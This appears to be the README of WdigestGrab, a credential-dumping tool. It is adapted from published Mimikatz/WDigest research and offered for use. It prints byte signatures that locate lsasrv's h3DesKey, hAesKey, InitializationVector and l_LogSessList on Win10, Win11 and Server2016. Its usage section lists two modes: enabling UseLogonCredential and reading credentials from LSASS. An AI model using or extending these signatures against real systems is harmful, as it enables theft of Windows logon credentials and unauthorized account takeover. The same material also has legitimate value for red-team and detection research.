

# WdigestGrab

This project is a modification of XPN's exploration of [WDigest](https://blog.xpnsec.com/exploring-mimikatz-part-1/)(with great credit to him for his research.), adding improvements to the signature matching process for keys like h3DesKey, hAesKey, and InitializationVector.

<img src=".\Img\AES3DESIV.png" alt="AES3DESIV" style="zoom:80%;" /> 

For the `h3DesKey`, `hAesKey`, and IV, the approach used to locate the AES key and add an offset has been changed. The offset varies across different operating systems, so it has been updated to match the signatures of these three values separately.

```cpp
// Pattern for h3DesKey
//rax, [rbp - 20h]
//r9d, dword ptr[rbp - 2Ch]
//lea rdx, [lsasrv!h3DesKey(00007ff9`27ad6680)]
unsigned char desKeyPattern[] = { 0x48, 0x8D, 0x45, 0xE0, 0x44, 0x8B, 0x4D ,0xD4 ,0x48 ,0x8D ,0x15 }; // Pattern for h3DesKey


// Pattern for hAesKey
//and dword ptr[rsp + 30h], 0
//lea rax, [rbp - 20h]
//mov r9d, dword ptr[rbp - 28h]
//lea rdx, [lsasrv!hAesKey(00007ff9`27ad6678)]
unsigned char aesKeyPattern[] = { 0x83, 0x64, 0x24, 0x30, 0x00, 0x48, 0x8D, 0x45, 0xE0, 0x44, 0x8B, 0x4D, 0xD8, 0x48, 0x8D, 0x15 }; // Pattern for hAesKey


// Pattern for InitializationVector
//lea r9d, [rsi - 0Eh]
//mov r8d, esi
//lea rdx, [lsasrv!InitializationVector(00007ff9`27ad6668)]
unsigned char initVectorPattern[] = { 0x44, 0x8D, 0x4E, 0xF2, 0x44, 0x8B, 0xC6, 0x48, 0x8D, 0x15 }; // Pattern for InitializationVector
```

The pointer pattern for `l_LogSessList` does not match on Win11 due to hardcoded values, as shown below:

<img src=".\Img\l_LogSessList.png" alt="l_LogSessList" style="zoom:80%;" /> 

To address this, a signature-based matching approach was added.

```cpp
// For Win10
// .text:000000018001A47A lea rcx, ?l_LogSessList@@3U_LIST_ENTRY@@A ; _LIST_ENTRY l_LogSessList
// .text:000000018001A481 cmp rbx, rcx
// .text:000000018001A484 jz short loc_18001A4A3
unsigned char l_LogSessListPatternWin10[] = { 0x48, 0x3b, 0xd9, 0x74 };

// For Win11
// .text:0000000180028DEE lea rcx, ? l_LogSessList@@3U_LIST_ENTRY@@A; _LIST_ENTRY l_LogSessList
// .text:0000000180028DF5 lea rbx, [r14 + 4]
// .text:0000000180028DF9 cmp rsi, rcx
// .text:0000000180028DFC jz short loc_180028E1B
unsigned char l_LogSessListPatternWin11[] = { 0x49, 0x8d, 0x5e, 0x04, 0x48, 0x3b, 0xf1, 0x74 };
```

The tests were successful on specific versions of Win10, Server2016, and Win11

<img src=".\Img\win10.png" alt="win10" style="zoom:80%;" /> 

<img src=".\Img\win11.png" alt="win11" style="zoom:80%;" /> <img src=".\Img\server2016.png" alt="server2016" style="zoom:80%;" /> 

Usage:

```
GrabTools.exe mode 
[+]	-> 1 Enable g_fParameter_UseLogonCredential\n");
[+]	-> 2 Read Cred From Lsass\n");
```



